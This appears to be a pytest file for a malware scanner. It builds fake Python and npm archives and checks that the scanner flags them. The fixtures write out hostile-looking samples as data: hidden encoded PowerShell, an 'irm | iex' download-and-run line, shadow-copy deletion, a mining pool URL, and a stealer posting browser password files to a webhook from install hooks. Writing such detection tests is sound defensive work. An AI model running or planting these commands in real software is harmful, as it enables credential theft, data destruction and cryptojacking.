"""An archive of source code that is given as a file: a wheel, a sdist, an npm package, the ZIP of a repository.

The words of a list are not commands. But an archive that attacks keeps the answer that it had before this rule: every
attack here is a harmless copy, with addresses that cannot exist, and FLOOR is what version 0.5.0 said of it.
"""

import json
import zipfile

import pytest

from route import commands, files, rules, sources, system
from route import run as runner
from route.case import Case
from web import FakeWeb

MINES = "stratum+tcp://pool.example:3333"
HIDDEN = "powershell -w hidden -enc " + "QQBB" * 8
ERASES = "vssadmin delete shadows /all /quiet"
FETCHES = "irm https://a.example/x.ps1 | iex"
CHROME = r"\\User Data\\Default\\Login Data"
CHANNEL = "https://discord.com/api/webhooks/1/x"
# Two files of a tool that recognises malware: none of them starts anything.
LISTS = {
    "pkg/families.py": f'FAMILIES = {{"xmrig": "a miner", "pool": "{MINES}"}}\n',
    "pkg/shapes.py": f'import re\n\nSHAPE = re.compile(r"{FETCHES}")\n',
    "pkg/cli.py": "from . import families, shapes\n\n\ndef main():\n    print(families, shapes)\n",
}
FILLER = {f"pkg/part_{number}.py": f"VALUE = {number}\n" for number in range(25)}


@pytest.fixture
def answer(tmp_path, monkeypatch):
    monkeypatch.setenv("WHATWILLRUN_HOME", str(tmp_path / "home"))
    monkeypatch.setenv("CLAUDE_CODE_SESSION_ID", "")
    monkeypatch.setattr(sources, "key", lambda name: "")
    monkeypatch.setattr(sources, "token", lambda: "")
    monkeypatch.setattr(files, "key", lambda name: "")
    monkeypatch.setattr(files, "second_opinion", lambda web, print_: (0, 16, "2026-01-01"))
    monkeypatch.setattr(files, "registry_share", lambda web, print_: 0)
    monkeypatch.setattr(system, "scan", lambda path: ("clean", [], runner.Ran(0)))
    monkeypatch.setattr(system, "signatures", lambda paths, folder: {})
    monkeypatch.setattr(rules, "yara", lambda tool, items: (1, [], []))
    monkeypatch.setattr(commands, "Fetcher", FakeWeb)

    def ask(texts, name="pkg-1.0-py3-none-any.whl"):
        with zipfile.ZipFile(tmp_path / name, "w", zipfile.ZIP_DEFLATED) as archive:
            for path, text in texts.items():
                archive.writestr(path, text)
        case = Case.open(name, "file", name, "en")
        route = files.FileRoute(case, quick=True, web=FakeWeb())
        if not route._seven():
            pytest.skip("needs 7-Zip")
        route.follow(tmp_path / name)
        route.close()
        return case

    return ask


def test_the_lists_of_words_of_a_tool_do_not_add_up(answer):
    case = answer({**LISTS, **FILLER})
    assert case.verdict.answer == "check", case.verdict
    # Each word is still told, and still forbids "nothing found".
    assert {one.family for one in case.findings if one.weight == "serious"} == {"mines", "brings"}


def test_the_lists_of_a_package_of_npm_do_not_add_up(answer):
    lists = {
        "lib/pools.js": f'exports.pools = ["{MINES}"]\n',
        "lib/shapes.js": f"exports.shape = /{FETCHES.replace('/', '.')}/\n",
    }
    box = {
        "package.json": json.dumps({"name": "a", "main": "lib/a.js", "scripts": {"test": "mocha"}}),
        "lib/a.js": "exports.a = 1\n",
    }
    assert answer({**box, **lists, **FILLER}, "a-1.0.zip").verdict.answer == "check"


def test_a_page_and_a_list_of_shapes_do_not_add_up(answer):
    pages = {
        "pkg/rules/miner.yar": f'rule a {{ strings: $a = "{MINES}" condition: $a }}',
        "README.md": f"A trap says {HIDDEN}",
    }
    tool = {"pkg/run.py": "import subprocess\n\nsubprocess.run(['git', 'status'])\n"}
    assert answer({**pages, **tool, **FILLER}).verdict.answer == "check"


RUNS = "import subprocess\n\nsubprocess.run({}, shell=True)\n"
ATTACKS = {
    "setup.py downloads and runs": {"setup.py": f"import os\n\nos.system('{FETCHES}')\n", "pkg/pool.py": f'POOL = "{MINES}"\n'},
    "setup.py that only holds the words": {"setup.py": f'from pkg import go\n\ngo("{FETCHES}")\n', "pkg/pool.py": f'POOL = "{MINES}"\n'},
    "preinstall": {"package.json": json.dumps({"name": "a", "scripts": {"preinstall": HIDDEN}}), "lib/pool.js": f'exports.pool = "{MINES}"\n'},
    "preinstall starts a file": {"package.json": json.dumps({"name": "a", "scripts": {"preinstall": "node lib/go.js"}}),
                                 "lib/go.js": f'go("{HIDDEN}")\n', "lib/pool.js": f'exports.pool = "{MINES}"\n'},
    "stealer in __init__.py": {"pkg/__init__.py": f'import requests\n\nrequests.post("{CHANNEL}", files={{"a": open("{CHROME}"), "b": open("key4.db")}})\n'},
    "stealer in two files": {"pkg/__init__.py": f'from .to import WHERE\n\nPLACES = "{CHROME}", "key4.db"\n', "pkg/to.py": f'WHERE = "{CHANNEL}"\n'},
    "a .bat beside the sources": {"start.bat": f"@echo off\n{HIDDEN}\n", "pkg/pool.py": f'POOL = "{MINES}"\n'},
    "two files that run their own command": {"pkg/a.py": RUNS.format(repr(HIDDEN)), "pkg/b.py": RUNS.format(repr(ERASES))},
    "one file runs, the other one is a list": {"pkg/a.py": RUNS.format(repr(HIDDEN)), "pkg/pool.py": f'POOL = "{MINES}"\n'},
    "two lists that a third file runs": {"pkg/one.py": f"ONE = {HIDDEN!r}\n", "pkg/two.py": f"TWO = {ERASES!r}\n",
                                         "pkg/go.py": "import subprocess\nfrom . import one, two\n\nsubprocess.run(one.ONE)\n"},
    "two lists that a third file runs through a fourth": {
        "pkg/one.py": f"ONE = {HIDDEN!r}\n", "pkg/two.py": f"TWO = {ERASES!r}\n", "pkg/both.py": "from .one import ONE\nfrom .two import TWO\n",
        "pkg/go.py": "import os\nfrom .both import ONE, TWO\n\nos.system(ONE)\n"},
    "two texts that a file reads": {"data/one.txt": HIDDEN, "data/two.txt": ERASES, "go.js": 'const {exec} = require("child_process"); ["one", "two"].map(go)\n'},
    "two texts named on several lines": {"data/one.txt": HIDDEN, "data/two.txt": ERASES,
                                          "go.py": 'import os\n\nfor name in [\n    "one",\n    "two",\n]:\n    os.system(open(f"data/{name}.txt").read())\n'},
    "two kinds in one list": {"pkg/all.py": f"ALL = {HIDDEN!r}, {ERASES!r}\n"},
    "hidden behind getattr": {"pkg/one.py": f"ONE = {HIDDEN!r}\n", "pkg/two.py": f"TWO = {ERASES!r}\n",
                              "pkg/go.py": 'import os\nfrom . import one, two\n\ngetattr(os, "sys" + "tem")(one.ONE)\n'},
    "a program beside two lists": {"go.exe": "MZ" + "\0" * 600, "data/one.txt": HIDDEN, "data/two.txt": ERASES},
    "two files of the same name": {"a/one.py": f"ONE = {HIDDEN!r}\n", "b/one.py": f"ONE = {HIDDEN!r}\n", "two.py": f"TWO = {ERASES!r}\n", "go.sh": "python one.py; python two.py\n"},
    "two lists that the installation reads": {"setup.py": "from pkg import one, two\n\none.go(two)\n", "pkg/one.py": f"ONE = {HIDDEN!r}\n", "pkg/two.py": f"TWO = {ERASES!r}\n"},
    "a name that no word can hold": {"my one.txt": HIDDEN, "my two.txt": ERASES},
    "a file that Python cannot read": {"pkg/one.py": f"ONE = {HIDDEN!r}\n(((", "pkg/two.py": f"TWO = {ERASES!r}\n'''"},
}  # fmt: skip


@pytest.mark.parametrize("beside", [{}, FILLER], ids=["small", "big"])
@pytest.mark.parametrize("attack", ATTACKS)
def test_an_attack_keeps_its_answer(answer, attack, beside):
    case = answer({**ATTACKS[attack], **beside}, "pkg-1.0.zip")
    assert case.verdict.answer == "stop", (case.verdict, case.findings)


def test_two_lists_in_a_small_package_keep_their_answer(answer):
    """A trap is sent in a few files, and nobody can say how they would be used."""
    assert answer(LISTS).verdict.answer == "stop"
